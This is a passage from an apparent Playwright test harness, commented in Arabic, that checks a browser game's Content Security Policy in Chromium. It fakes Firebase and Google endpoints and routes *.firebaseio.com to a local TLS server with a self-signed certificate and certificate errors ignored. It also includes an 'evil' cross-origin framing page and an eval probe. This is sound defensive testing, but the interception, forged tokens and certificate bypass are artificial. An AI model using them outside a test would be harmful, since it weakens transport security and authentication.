// 3.3د: اللعبة الحقيقية في Chromium الحقيقي بسياسة CSP المنشورة (وسم meta في index.html كما على GitHub Pages).
// المتصفح نفسه يطبّق السياسة — فكل ما تمنعه يظهر حدثاً securitypolicyviolation أو رسالة "Refused to…" — والفحص يطلب صفراً.
//  • الملفات من خادم محلي على /jazma/ (كالموقع)؛ حزمة Firebase 10.12.0 الحقيقية (من tests/realsdk/node_modules) مكان gstatic؛
//  • حساب Firebase (identitytoolkit/securetoken) وهمي يعطي ضيفاً؛ القاعدة: WebSocket حقيقي (wss) إلى *.firebaseio.com — المتصفح يحلّ
//    الاسم إلى 127.0.0.1:443 (host-resolver-rules) وخادم TLS محلي بشهادة مؤقتة يسلّمه للخادم
//    الوهمي FakeRTDB (بقواعد الأمان الحقيقية)، ويُعلن خادماً فرعياً s-csp-1.firebaseio.com كما يفعل Firebase؛ وlong-polling مُطفأ (rtdbSetup.js).
//    (لا routeWebSocket من Playwright: يستبدل WebSocket في الصفحة بنسخة وهمية فلا يمرّ الاتصال على CSP أصلاً — كانت طفرة "بلا wss" تنجو)؛
//  • نافذة Google: gapi وهمي من apis.google.com يفتح إطار firebaseapp.com — يُفحص التحميل والإطار، لا gapi الحقيقي (حدّ: الفحص اليدوي).
// كل طلب لمضيف خارجي لم يُزيَّف يُسجَّل ويُقطع (لا شيء يخرج للإنترنت).
// التشغيل: node tests/browser/run.mjs   (JAZAM_DIR=نسخة أخرى للطفرات)
import { createRequire } from 'node:module';
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import https from 'node:https';
import os from 'node:os';
import { execFileSync } from 'node:child_process';

const require = createRequire(import.meta.url);
const { chromium, devices } = require('playwright');
const HERE = path.dirname(fileURLToPath(import.meta.url));
const PROJECT = process.env.JAZAM_DIR || path.resolve(HERE, '../..');
const SDK = path.resolve(HERE, '../realsdk/node_modules/firebase');
await import('../realsdk/prepare.mjs');                       // .gen/sdk-hash.mjs للخادم الوهمي
const { FakeRTDB } = await import('../realsdk/fakertdb.mjs');
const Websocket = createRequire(new URL('../realsdk/package.json', import.meta.url))('faye-websocket');
const ONLY = (process.argv.find(a => a.startsWith('--only=')) || '').slice(7);
const VERBOSE = process.argv.includes('-v');

// ── خادم ملفات اللعبة ─────────────────────────────────────────────
const MIME = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.png': 'image/png',
  '.svg': 'image/svg+xml', '.wav': 'audio/wav', '.mp3': 'audio/mpeg', '.txt': 'text/plain' };
const missing = [];
const files = http.createServer((q, r) => {
  const u = new URL(q.url, 'http://x');
  if (!u.pathname.startsWith('/jazma/')) { r.statusCode = 404; return r.end(); }
  // ملف فحص (ليس من اللعبة): يُخدم من الموقع فيُعامَل كشيفرة الصفحة
  if (u.pathname === '/jazma/__csp_probe__/codegen.js') { r.setHeader('content-type', 'text/javascript'); return r.end(PROBE_CODEGEN); }
  let rel = decodeURIComponent(u.pathname.slice('/jazma/'.length)) || 'index.html';
  const f = path.join(PROJECT, rel);
  if (!f.startsWith(PROJECT) || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { missing.push(u.pathname); r.statusCode = 404; return r.end('nf'); }
  r.setHeader('content-type', MIME[path.extname(f)] || 'application/octet-stream');
  r.setHeader('cache-control', 'no-store');
  r.end(fs.readFileSync(f));
}).listen(0, '127.0.0.1');
await new Promise(r => files.once('listening', r));
const ORIGIN = `http://127.0.0.1:${files.address().port}`;
// موقع آخر (localhost ≠ 127.0.0.1) يضع اللعبة في إطار
const other = http.createServer((q, r) => { r.setHeader('content-type', 'text/html'); r.end(`<!doctype html><h1>evil</h1><iframe src="${ORIGIN}/jazma/index.html" width="400" height="600"></iframe>`); }).listen(0, '127.0.0.1');
await new Promise(r => other.once('listening', r));
const OTHER = `http://localhost:${other.address().port}`;
// خادم القاعدة: TLS على 127.0.0.1:443 بشهادة مؤقتة لـ*.firebaseio.com — يسلّم كل WebSocket للخادم الوهمي للسيناريو الحالي
const CERT_DIR = fs.mkdtempSync(path.join(os.tmpdir(), 'jazam-csp-'));
execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', path.join(CERT_DIR, 'k.pem'), '-out', path.join(CERT_DIR, 'c.pem'),
  '-days', '2', '-subj', '/CN=*.firebaseio.com', '-addext', 'subjectAltName=DNS:*.firebaseio.com'], { stdio: 'ignore' });
let WS_NOW = null;   // { rtdb, log, mode } — السيناريوهات متتالية
const wsTls = https.createServer({ key: fs.readFileSync(path.join(CERT_DIR, 'k.pem')), cert: fs.readFileSync(path.join(CERT_DIR, 'c.pem')) }, (q, r) => {
  if (WS_NOW) WS_NOW.log.lp.push('https ' + q.headers.host + q.url.slice(0, 60)); r.statusCode = 404; r.end();
});
wsTls.on('upgrade', (req, sock, body) => {
  const cur = WS_NOW; if (!cur) return sock.destroy();
  cur.log.ws.push(String(req.headers.host || '').split(':')[0]);
  if (cur.mode === 'fail' || !Websocket.isWebSocket(req)) return sock.destroy();
  const w = new Websocket(req, sock, body);
  (cur.log.wsConns = cur.log.wsConns || []).push(w);
  cur.rtdb.accept(w);
});
await new Promise((res, rej) => { wsTls.once('error', rej); wsTls.listen(443, '127.0.0.1', res); });
const APP = `${ORIGIN}/jazma/index.html`;

// ── أدوات ─────────────────────────────────────────────────────────
const sleep = ms => new Promise(r => setTimeout(r, ms));
const b64u = o => Buffer.from(JSON.stringify(o)).toString('base64url');
function jwt(uid) {
  const now = Math.floor(Date.now() / 1000);
  return b64u({ alg: 'RS256', kid: 'csp', typ: 'JWT' }) + '.' + b64u({ iss: 'https://securetoken.google.com/jazma-e17c5', aud: 'jazma-e17c5', auth_time: now,
    user_id: uid, sub: uid, iat: now, exp: now + 3600, firebase: { identities: {}, sign_in_provider: 'anonymous' }, provider_id: 'anonymous' }) + '.c2ln';
}
const CORS = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': 'GET,POST,OPTIONS' };
const results = [];
let failed = 0;
function suite(title) {
  const r = { title, pass: 0, fail: 0, notes: [] };
  r.ok = (c, m) => { if (c) r.pass++; else { r.fail++; r.notes.push('❌ ' + m); } };
  results.push(r); return r;
}

// سياق متصفح بكل التزييف: يعيد { context, rtdb, log } — log: الطلبات الخارجية، اتصالات القاعدة، المخالفات، الأخطاء
// shared: قاعدة سيناريو سابق في السيناريو نفسه (3.6أ: صفحتان لاعبان على قاعدة واحدة — كلٌّ بحسابه)
async function makeContext(browser, { uid = 'userA', ws = 'ok', sw = 'block', initLocalStorage = null, device = null, tokenTtl = '3600', shared = null, registered = null } = {}) {
  const rtdb = shared || new FakeRTDB({ order: 'rules-first' });
  if (!shared) { rtdb.delay = 2; await rtdb.listen(0); }
  // المصافحة تُعلن خادماً فرعياً (كـ s-gke-…firebaseio.com الحقيقي) — فإعادة الاتصال تذهب إليه وتمرّ على السياسة أيضاً
  const accept0 = rtdb.accept.bind(rtdb);
  rtdb.accept = (w) => { const send = w.send.bind(w); w.send = (m) => { try { const o = JSON.parse(m); if (o.t === 'c' && o.d && o.d.t === 'h') { o.d.d.h = 's-csp-1.firebaseio.com'; m = JSON.stringify(o); } } catch {} return send(m); }; return accept0(w); };
  const context = await browser.newContext({ ...(device || { viewport: { width: 420, height: 860 } }), serviceWorkers: sw, locale: 'ar', ignoreHTTPSErrors: true });
  const log = { external: [], ws: [], lp: [], frames: [], gapi: [], auth: [], viol: [], consoleCsp: [], pageErrors: [], console: [] };
  WS_NOW = { rtdb, log, mode: ws };
  // يُسجَّل في كل إطار قبل أي شيفرة: المخالفات، والعامل (Worker) يُعدّ
  await context.addInitScript(({ ls }) => {
    try { if (ls && window.top === window) for (const [k, v] of Object.entries(ls)) localStorage.setItem(k, v); } catch {}
    document.addEventListener('securitypolicyviolation', e => {
      try { (window.top.__csp = window.top.__csp || []).push({ d: e.effectiveDirective, u: String(e.blockedURI).slice(0, 160), s: e.sourceFile ? String(e.sourceFile).slice(-60) + ':' + e.lineNumber : '', where: location.href.slice(0, 80), sample: e.sample }); } catch {}
    });
    if (window.top === window && window.Worker) {
      const W = window.Worker;
      window.__wk = { made: 0, msgs: 0, errs: 0 };
      window.Worker = class extends W {
        constructor(...a) { super(...a); window.__wk.made++; this.addEventListener('message', () => window.__wk.msgs++); this.addEventListener('error', () => window.__wk.errs++); }
      };
    }
  }, { ls: initLocalStorage });
  // كل ما يخرج لمضيف خارجي: يُسجَّل ويُقطع — إلا ما يزيَّف تحته (المسجَّل لاحقاً يسبق)
  await context.route(url => !String(url).startsWith(ORIGIN) && !String(url).startsWith(OTHER), route => { log.external.push(route.request().url()); return route.abort('blockedbyclient'); });
  await context.route(/^https:\/\/www\.gstatic\.com\/firebasejs\/10\.12\.0\/(firebase-[a-z-]+\.js)$/, route => {
    const name = route.request().url().split('/').pop();
    const f = path.join(SDK, name);
    if (!fs.existsSync(f)) return route.fulfill({ status: 404, headers: CORS, body: '' });
    return route.fulfill({ status: 200, headers: { ...CORS, 'content-type': 'text/javascript' }, body: fs.readFileSync(f, 'utf8') });
  });
  const authHandler = async route => {
    const req = route.request(), u = new URL(req.url());
    log.auth.push(req.method() + ' ' + u.host + u.pathname);
    if (req.method() === 'OPTIONS') return route.fulfill({ status: 204, headers: CORS });
    const tok = jwt(uid), json = (o, s = 200) => route.fulfill({ status: s, headers: { ...CORS, 'content-type': 'application/json' }, body: JSON.stringify(o) });
    let body = {}; try { body = JSON.parse(req.postData() || '{}'); } catch {}
    // tokenTtl قصير ← الحزمة تجدّد الرمز فوراً عبر securetoken (لتُفحص في السياسة)
    if (u.pathname.endsWith('/accounts:signUp')) return json({ kind: 'identitytoolkit#SignupNewUserResponse', idToken: tok, refreshToken: 'r-' + uid, expiresIn: tokenTtl, localId: uid });
    if (u.pathname.endsWith('/accounts:lookup')) return json({ kind: 'identitytoolkit#GetAccountInfoResponse', users: [{ localId: uid, createdAt: '1700000000000', lastLoginAt: '1700000000000', providerUserInfo: [], ...(registered ? { email: 'player@example.invalid', emailVerified: true, displayName: registered, providerUserInfo: [{ providerId: 'password', email: 'player@example.invalid', federatedId: 'player@example.invalid', rawId: 'player@example.invalid', displayName: registered }] } : {}) }] });
    if (u.pathname.endsWith('/accounts:update')) return json({ kind: 'identitytoolkit#SetAccountInfoResponse', localId: uid, displayName: body.displayName, providerUserInfo: [], idToken: tok, refreshToken: 'r-' + uid, expiresIn: '3600' });
    if (u.pathname.endsWith('/v1/token')) return json({ access_token: tok, expires_in: '3600', token_type: 'Bearer', refresh_token: 'r-' + uid, id_token: tok, user_id: uid, project_id: 'jazma-e17c5' });
    if (u.pathname.endsWith('/v1/projects')) return json({ projectId: 'jazma-e17c5', authorizedDomains: ['127.0.0.1', 'localhost'] });
    return json({ error: { code: 400, message: 'CSP_FAKE_UNSUPPORTED ' + u.pathname } }, 400);
  };
  await context.route(/^https:\/\/identitytoolkit\.googleapis\.com\//, authHandler);
  await context.route(/^https:\/\/securetoken\.googleapis\.com\//, authHandler);
  // gapi وهمي بسلوك gapi الحقيقي الذي يعتمده Firebase: سكربت ثانٍ من apis.google.com، ثم إطار firebaseapp.com
  await context.route(/^https:\/\/apis\.google\.com\//, route => {
    const u = route.request().url(); log.gapi.push(u);
    const js = u.includes('/js/api.js') ? GAPI_LOADER : 'window.__gapiPart = (window.__gapiPart || 0) + 1;';
    return route.fulfill({ status: 200, headers: { ...CORS, 'content-type': 'text/javascript' }, body: js });
  });
  await context.route(/^https:\/\/jazma-e17c5\.firebaseapp\.com\//, route => {
    log.frames.push(route.request().url());
    return route.fulfill({ status: 200, headers: { 'content-type': 'text/html' }, body: '<!doctype html><title>auth</title><p>fake auth frame</p>' });
  });
  // long-polling: سكربتات (وإطار الانقطاع) من *.firebaseio.com — أمر "start" ثم انتظار فارغ
  await context.route(/^https:\/\/[^/]+\.firebaseio\.com\/\.lp/, route => {
    const u = new URL(route.request().url()); log.lp.push(route.request().resourceType() + ' ' + u.host + u.pathname + '?' + [...u.searchParams.keys()].join(','));
    const cb = u.searchParams.get('cb');
    const body = u.searchParams.get('start') === 't' && cb
      ? `(function(){var w=window.parent||window;var f=w['pLPCommand${cb}'],g=w['pRTLPCB${cb}'];if(f)f('start','csp-id','csp-pw');` +
        `if(g)g(0,[{t:'c',d:{t:'h',d:{ts:${Date.now()},v:'5',h:'s-csp-1.firebaseio.com',s:'sess_lp'}}}]);})();`
      : u.searchParams.has('dframe') ? '<!doctype html><title>d</title>' : '/* poll */';
    return route.fulfill({ status: 200, headers: { 'content-type': u.searchParams.has('dframe') ? 'text/html' : 'text/javascript' }, body });
  });
  // صور حسابات Google: صورة صغيرة
  await context.route(/^https:\/\/[^/]+\.googleusercontent\.com\//, route => route.fulfill({ status: 200, headers: { 'content-type': 'image/png' }, body: PNG_1x1 }));
  context.on('page', p => watchPage(p, log));
  if (process.env.CSP_DEBUG) context.on('request', q => { if (!q.url().startsWith(ORIGIN)) console.log('REQ', q.resourceType(), q.url().slice(0, 140)); });
  return { context, rtdb, log, close: async () => { await context.close(); if (!shared) rtdb.close(); } };
}
function watchPage(p, log) {
  p.on('console', m => {
    const t = m.text();
    if (/Content Security Policy|Refused to (load|execute|apply|connect|frame|evaluate|create)/i.test(t)) log.consoleCsp.push(t.slice(0, 220));
    if (m.type() === 'error') log.console.push(t.slice(0, 200));
    if (/permission_denied|PERMISSION_DENIED/.test(t)) (log.denied = log.denied || []).push(t.slice(0, 200));   // 2أ: رفض القواعد في الـconsole (تحذيرات Firebase)
    if (process.env.CSP_DEBUG) console.log('CON', m.type(), t.slice(0, 200));
  });
  p.on('pageerror', e => log.pageErrors.push(String(e && e.message || e).slice(0, 200)));
}
const GAPI_LOADER = `(function(){
  var onload = new URL(document.currentScript.src).searchParams.get('onload');
  function Ctx(){}
  Ctx.prototype.open = function(opts, cb){
    var el = document.createElement('iframe'); el.src = opts.url;
    var a = opts.attributes || {};
    for (var k in a) { if (k === 'style') { for (var s in a.style) el.style[s] = a.style[s]; } else el.setAttribute(k, a[k]); }
    var loaded = new Promise(function(r){ el.addEventListener('load', r); });
    (opts.where || document.body).appendChild(el);
    var obj = { restyle: function(){ return Promise.resolve(); }, ping: function(f){ return loaded.then(function(){ if (f) f(); }); },
      register: function(){}, unregister: function(){}, send: function(){}, el: el };
    window.__gapiIframe = el;
    return Promise.resolve(cb ? cb(obj) : obj).then(function(){ return obj; });
  };
  var ctx = new Ctx();
  window.gapi = { load: function(name, o){
      var s = document.createElement('script');
      s.src = 'https://apis.google.com/_/scs/abc-static/_/js/k=gapi.lb.en.csp/m=' + encodeURIComponent(name) + '/rt=j';
      s.onload = function(){ window.gapi.iframes = { CROSS_ORIGIN_IFRAMES_FILTER: {}, Iframe: function(){}, getContext: function(){ return ctx; } }; (o.callback || o)(); };
      s.onerror = function(){ o.ontimeout && o.ontimeout(); };
      document.head.appendChild(s);
    } };
  setTimeout(function(){ if (window[onload]) window[onload](); }, 0);
})();`;
const PROBE_CODEGEN = `(function(){ var o = window.__codegen = {};
  try { o.eval = String(eval('1+1')); } catch (e) { o.eval = e.name; }
  try { o.fn = String(new Function('return 2')()); } catch (e) { o.fn = e.name; }
  try { setTimeout('window.__st = 1', 0); } catch (e) {}
  setTimeout(function(){ o.strTimeout = window.__st === 1 ? 'ran' : 'blocked'; }, 60);
})();`;
const PNG_1x1 = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64');

const violations = async (page) => (await page.evaluate(() => window.__csp || []).catch(() => [])) || [];
async function settleNoViolations(r, page, log, label) {
  const v = await violations(page);
  r.ok(v.length === 0 && log.consoleCsp.length === 0, `${label}: مخالفات CSP ${v.length + log.consoleCsp.length} — ${JSON.stringify(v.slice(0, 4))} ${log.consoleCsp.slice(0, 3).join(' | ')}`);
  const errs = log.pageErrors.filter(e => !/CSP_FAKE_UNSUPPORTED/.test(e));
  r.ok(errs.length === 0, `${label}: أخطاء في الصفحة: ${errs.slice(0, 4).join(' | ')}`);
}
// صورة الـcanvas: ألوان مختلفة كثيرة = pixi رسم اللوحة (يُفكّ في صفحة فارغة بلا سياسة)
async function canvasColors(browser, page) {
  const el = await page.$('canvas'); if (!el) return 0;
  const png = (await el.screenshot()).toString('base64');
  const blank = await browser.newPage();
  const n = await blank.evaluate(async (b64) => {
    const bin = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
    const bmp = await createImageBitmap(new Blob([bin], { type: 'image/png' }));
    const c = new OffscreenCanvas(bmp.width, bmp.height), x = c.getContext('2d'); x.drawImage(bmp, 0, 0);
    const d = x.getImageData(0, 0, bmp.width, bmp.height).data, set = new Set();
    for (let i = 0; i < d.length; i += 4 * 7) set.add((d[i] >> 3) << 10 | (d[i + 1] >> 3) << 5 | (d[i + 2] >> 3));
    return set.size;
  }, png);
  await blank.close();
  return n;
}
async function guestLogin(page, log) {
  await page.goto(APP);
  await page.waitForSelector('#guest-btn', { state: 'visible', timeout: 20000 });
  return guestLoginFromHere(page, log);
}
async function guestLoginFromHere(page, log) {
  await page.click('#guest-btn');
  try {
    await page.waitForFunction(() => document.querySelectorAll('#mode-cards .mode-card').length > 0 && getComputedStyle(document.getElementById('auth-screen')).display === 'none', null, { timeout: 25000 });
  } catch (e) {
    const st = await page.evaluate(() => ({ cards: document.querySelectorAll('#mode-cards .mode-card').length, auth: getComputedStyle(document.getElementById('auth-screen')).display,
      err: document.getElementById('auth-error')?.textContent, btn: document.getElementById('guest-btn')?.textContent, csp: window.__csp })).catch(x => String(x));
    throw new Error('دخول الضيف لم يكتمل: ' + JSON.stringify({ st, auth: log && log.auth, ws: log && log.ws, lp: log && log.lp, ext: log && log.external, errs: log && log.pageErrors, con: log && log.console.slice(0, 6), ccsp: log && log.consoleCsp }));
  }
}

// ════════════════════════════════════════════════════════════════
// بلا وكيل الشبكة (كل خارجي مزيَّف أو مقطوع)، و*.firebaseio.com ← 127.0.0.1 (خادم TLS المحلي)
const browser = await chromium.launch({ env: Object.fromEntries(Object.entries(process.env).filter(([k]) => !/proxy/i.test(k))), proxy: undefined,
  args: ['--no-proxy-server', '--host-resolver-rules=MAP *.firebaseio.com 127.0.0.1', '--ignore-certificate-errors'] });
const SCEN = [];
const scenario = (name, fn) => SCEN.push([name, fn]);

scenario('boot', async () => {
  const r = suite('3.3د متصفح: فتح اللعبة بالسياسة — شاشة الدخول، pixi محلي بلا eval، حزمة Firebase من gstatic، بلا مخالفة');
  const { context, log, close } = await makeContext(browser);
  const page = await context.newPage();
  await page.goto(APP);
  await page.waitForSelector('#guest-btn', { state: 'visible', timeout: 20000 });
  await sleep(1500);
  const info = await page.evaluate(() => ({ csp: !!document.querySelector('meta[http-equiv="Content-Security-Policy"]'), pixi: typeof PIXI, ver: window.PIXI && PIXI.VERSION,
    ver2: window.JAZAM_VERSION, ps: (() => { const s = getComputedStyle(document.getElementById('password-strength')); return [s.fontSize, s.minHeight, s.textAlign, s.marginTop].join(' '); })() }));
  r.ok(info.csp, 'وسم CSP في الصفحة');
  r.ok(info.pixi === 'object' && info.ver === '8.1.0', `pixi 8.1.0 من lib/ (${info.pixi} ${info.ver})`);
  r.ok(info.ver2 && info.ver2 !== 'dev', `main.js تعمل (النسخة ${info.ver2})`);
  r.ok(info.ps === '13.6px 18px right -6px', `مؤشر قوة كلمة السر بتنسيقه السابق من css (${info.ps})`);
  await page.evaluate(() => { const i = document.getElementById('register-password'); i.value = 'Abc12345!'; i.dispatchEvent(new Event('input', { bubbles: true })); });
  const col = await page.evaluate(() => getComputedStyle(document.getElementById('password-strength')).color);
  r.ok(col === 'rgb(74, 222, 128)', `لون القوة يُضبط من JS (${col})`);
  r.ok(log.external.length === 0, `لا طلب لمضيف خارجي غير مزيَّف: ${log.external.slice(0, 5).join(' | ')}`);
  r.ok(missing.length === 0, `ملفات ناقصة: ${missing.join(', ')}`);
  await settleNoViolations(r, page, log, 'الفتح');
  await close();
});

scenario('guest-game', async () => {
  const r = suite('3.3د متصفح: دخول ضيف وتجديد رمزه، القاعدة عبر WebSocket وخادم فرعي، مباراة ضد الكمبيوتر (pixi يرسم + عامل الذكاء)، الإنجازات، الدليل، نافذة الترقية');
  const { context, rtdb, log, close } = await makeContext(browser, { tokenTtl: '10' });
  const page = await context.newPage();
  await guestLogin(page, log);
  await sleep(1500);
  r.ok(log.auth.some(a => a.includes('accounts:signUp')), `حساب الضيف عبر identitytoolkit (${log.auth.join(', ')})`);
  r.ok(log.auth.some(a => a.startsWith('POST securetoken.googleapis.com/v1/token')), `تجديد الرمز عبر securetoken (${log.auth.filter(a => a.includes('securetoken')).length})`);
  // قواعد التنسيق البديلة غير المرئية الآن تُقاس (لا قاعدة أقوى تغلبها — مراجعة 3.3د)
  const css2 = await page.evaluate(() => {
    const tm = getComputedStyle(document.getElementById('timer-mode-row')).marginTop;
    const row = document.createElement('div'); const b = document.createElement('span'); b.className = 'exit-badge'; b.textContent = 'x'; row.appendChild(b);
    document.getElementById('winner-details').appendChild(row);
    const cs = getComputedStyle(b), out = [tm, cs.fontSize, cs.color, cs.paddingLeft, cs.borderTopLeftRadius, cs.borderTopStyle].join(' ');
    row.remove(); return out;
  });
  r.ok(css2 === '8px 12.8px rgb(185, 28, 28) 7px 8px solid', `سطر المؤقّت وشارة الخروج بتنسيقهما السابق (${css2})`);
  r.ok(log.ws.length >= 1 && log.ws.every(h => /\.firebaseio\.com$/.test(h)), `اتصال القاعدة wss إلى *.firebaseio.com (${[...new Set(log.ws)].join('، ')})`);
  r.ok(rtdb.root && rtdb.root.profiles && rtdb.root.profiles.userA, 'ملف الضيف كُتب في القاعدة (فوق القواعد الحقيقية)');
  // خادم فرعي: يُقطع الاتصال فيعيده Firebase إلى الخادم الذي أعلنته المصافحة
  const before = log.ws.length;
  for (const w of log.wsConns || []) { try { w.close(); } catch {} }
  await page.waitForFunction(() => true); for (let i = 0; i < 40 && log.ws.length <= before; i++) await sleep(250);
  r.ok(log.ws.slice(before).includes('s-csp-1.firebaseio.com'), `إعادة الاتصال إلى الخادم الفرعي s-csp-1.firebaseio.com تسمحها السياسة (${log.ws.slice(before).join('، ')})`);
  // مباراة ضد الكمبيوتر 3×3
  await page.evaluate(() => { const c = [...document.querySelectorAll('.chip')].find(x => x.textContent.trim() === '3×3'); c && c.click(); });
  await page.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('الكمبيوتر'))?.click());
  await page.click('#start-game');
  await page.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
  await sleep(1500);
  const colors = await canvasColors(browser, page);
  r.ok(colors >= 25, `pixi رسم اللوحة بـWebGL بلا eval (${colors} لوناً في الصورة)`);
  const wk0 = await page.evaluate(() => window.__wk);
  r.ok(wk0 && wk0.made >= 1 && wk0.errs === 0, `عامل الذكاء الاصطناعي (aiWorker.js) أُنشئ بلا خطأ (${JSON.stringify(wk0)})`);
  // نقرة على أول خط في الصف العلوي ← يرد الكمبيوتر من العامل
  const box = await (await page.$('canvas')).boundingBox();
  await page.mouse.click(box.x + box.width * 0.28, box.y + box.height * 0.12);
  await page.waitForFunction(() => window.__wk && window.__wk.msgs >= 1, null, { timeout: 12000 }).catch(() => {});
  const wk = await page.evaluate(() => window.__wk);
  r.ok(wk.msgs >= 1, `الكمبيوتر ردّ بحركة من العامل (${JSON.stringify(wk)})`);
  // الدليل (ألوان النوع من JS)
  await page.evaluate(async () => { const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v'); const m = await import(`/jazma/js/ui/guideUI.js?v=${v}`); m.openGuide(); });
  await sleep(400);
  const kinds = await page.evaluate(() => [...document.querySelectorAll('.gc-kind')].map(k => getComputedStyle(k).color + '|' + getComputedStyle(k).borderTopStyle));
  r.ok(kinds.length >= 3 && kinds.every(k => /^rgb\(\d+, \d+, \d+\)\|solid$/.test(k) && !k.startsWith('rgb(0, 0, 0)')) && kinds.includes('rgb(239, 68, 68)|solid'),
    `دليل الأدوات: ألوان النوع مطبّقة (${kinds.slice(0, 3).join(' ')})`);
  await page.evaluate(() => document.querySelector('.guide-close')?.click());
  await page.click('#restart').catch(() => {});
  await sleep(800);
  await page.evaluate(() => document.querySelectorAll('.confirm-yes, #confirm-yes').forEach(b => b.click()));
  await sleep(500);
  // الإنجازات (عرض الشريط من JS)
  await page.evaluate(() => document.getElementById('achievements-btn')?.click());
  await page.waitForSelector('.ach-progress-fill', { timeout: 8000 }).catch(() => {});
  const fill = await page.evaluate(() => { const f = document.querySelector('.ach-progress-fill'); return f ? [f.style.width, getComputedStyle(f).height] : null; });
  r.ok(fill && /^\d+%$/.test(fill[0]), `شريط الإنجازات بعرضه (${JSON.stringify(fill)})`);
  await page.evaluate(() => document.getElementById('close-achievements-btn')?.click());
  // نافذة الترقية (التنسيق من css)
  await page.evaluate(() => { document.getElementById('guest-upgrade-banner')?.classList.remove('hidden'); document.getElementById('upgrade-btn')?.click(); });
  await page.waitForSelector('#upgrade-box', { timeout: 5000 }).catch(() => {});
  const up = await page.evaluate(() => {
    const box = document.getElementById('upgrade-box'); if (!box) return null;
    const cs = id => getComputedStyle(document.getElementById(id)), w = el => Math.round(el.getBoundingClientRect().width);
    const inner = Math.round(box.clientWidth - parseFloat(getComputedStyle(box).paddingLeft) - parseFloat(getComputedStyle(box).paddingRight));
    return { inner, g: [w(document.getElementById('upgrade-google-btn')), cs('upgrade-google-btn').marginBottom], name: [w(document.getElementById('upgrade-name')), cs('upgrade-name').marginBottom],
      btn: w(document.getElementById('upgrade-email-btn')), err: cs('upgrade-error').marginTop,
      close: [w(document.getElementById('upgrade-close')), cs('upgrade-close').backgroundColor, cs('upgrade-close').color, cs('upgrade-close').borderTopStyle, cs('upgrade-close').marginTop] };
  });
  r.ok(up && up.g[0] === up.inner && up.g[1] === '12px' && up.name[0] === up.inner && up.name[1] === '8px' && up.btn === up.inner && up.err === '8px'
    && up.close[0] === up.inner && up.close[1] === 'rgba(0, 0, 0, 0)' && up.close[2] === 'rgb(102, 102, 102)' && up.close[3] === 'none' && up.close[4] === '12px',
    `نافذة ترقية الضيف بتنسيقها السابق (${JSON.stringify(up)})`);
  await settleNoViolations(r, page, log, 'الضيف والمباراة');
  r.ok(log.external.length === 0, `لا طلب لمضيف خارجي غير مزيَّف: ${log.external.slice(0, 5).join(' | ')}`);
  if (VERBOSE) console.log(log);
  await close();
});

// ── 3.6أ (المراجعة الأخيرة M2): الوصلات الحقيقية في main.js وboardRenderer.js — لا تمرّ بها المحاكاة (تستبدل اللوحة وتنسخ
// تهيئة الساعة) ولا tests/ui. صفحتان في Chromium (حسابان) على قاعدة واحدة بقواعدها: مباراة ثنائية 3×3 كاملة بالنقر على اللوحة —
// كل حركة في سجل المباراة مع الدور والساعة (clock: turnMoved)، والحركة الأخيرة تكتب النتيجة الطبيعية (final: {scores})؛
// ثم مباراة ثانية ينفد فيها بنك صاحب الدور: main.js يطلب "نفد الوقت" من الخادم (claimTimeout) — لا نهاية بعدّاد الجهاز وحده
// جاسوس على دوال onlineManager في الصفحة (الوحدة نفسها التي تستوردها اللعبة — بالرقم نفسه): يسجّل كل نداء ثم يمرّره كما هو.
// للوصلات التي لا يظهر أثرها في القاعدة إلا في سباق (الحركة الأخيرة تنتظر قبولها) أو في حالة نادرة (الساعة الاحتياطية)
const SPIED = ['settleFinal', 'ensureClock', 'initClock', 'timeOutSelfMulti', 'markSelfInactive', 'pushTurnSkip', 'startMultiGame', 'markWaitStart', 'clearRoundState'];
async function spy(page) {
  await page.evaluate(async (names) => {
    const v = new URL(document.querySelector('script[type=module]').src).searchParams.get('v');
    const m = await import('/jazma/js/firebase.js?v=' + v);
    window.__spy = {};
    for (const n of names) {
      const orig = m.onlineManager[n]; if (typeof orig !== 'function') continue;
      window.__spy[n] = [];
      m.onlineManager[n] = function (...a) {
        let rec; try { rec = JSON.parse(JSON.stringify(a.map(x => (typeof x === 'function' || (x && typeof x.then === 'function')) ? '<fn>' : x))); } catch { rec = ['?']; }
        window.__spy[n].push(rec);
        return orig.apply(this, a);
      };
    }
  }, SPIED);
}
const spied = (page) => page.evaluate(() => window.__spy || {});
async function duoPages(browser, label, { deviceA = null } = {}) {
  const A = await makeContext(browser, { uid: 'userA', device: deviceA });
  const B = await makeContext(browser, { uid: 'userB', shared: A.rtdb });
  const pa = await A.context.newPage(), pb = await B.context.newPage();
  await guestLogin(pa, A.log);
  await spy(pa);
  await pa.evaluate(() => { const c = [...document.querySelectorAll('.chip')].find(x => x.textContent.trim() === '3×3'); c && c.click(); });
  await pa.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
  await pa.waitForSelector('#player-name-input', { state: 'visible', timeout: 8000 });
  await pa.fill('#player-name-input', 'أحمد');
  await pa.click('#create-room-btn');
  await pa.waitForFunction(() => /^[A-Z0-9]{4}-[A-Z0-9]{4}$/.test(document.getElementById('room-code-display')?.textContent.trim() || ''), null, { timeout: 12000 });
  const code = (await pa.evaluate(() => document.getElementById('room-code-display').textContent.trim())).replace('-', '');
  await guestLogin(pb, B.log);
  await spy(pb);
  await pb.evaluate(() => [...document.querySelectorAll('#mode-cards .mode-card')].find(c => c.textContent.includes('أونلاين'))?.click());
  await pb.waitForSelector('#player-name-input', { state: 'visible', timeout: 8000 });
  await pb.fill('#player-name-input', 'باسل');
  await pb.fill('#room-code-input', code);
  await pb.click('#join-room-btn');
  await pa.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
  await pb.waitForSelector('canvas', { state: 'visible', timeout: 15000 });
  const rtdb = A.rtdb, room = () => roomWithLog(rtdb, code);
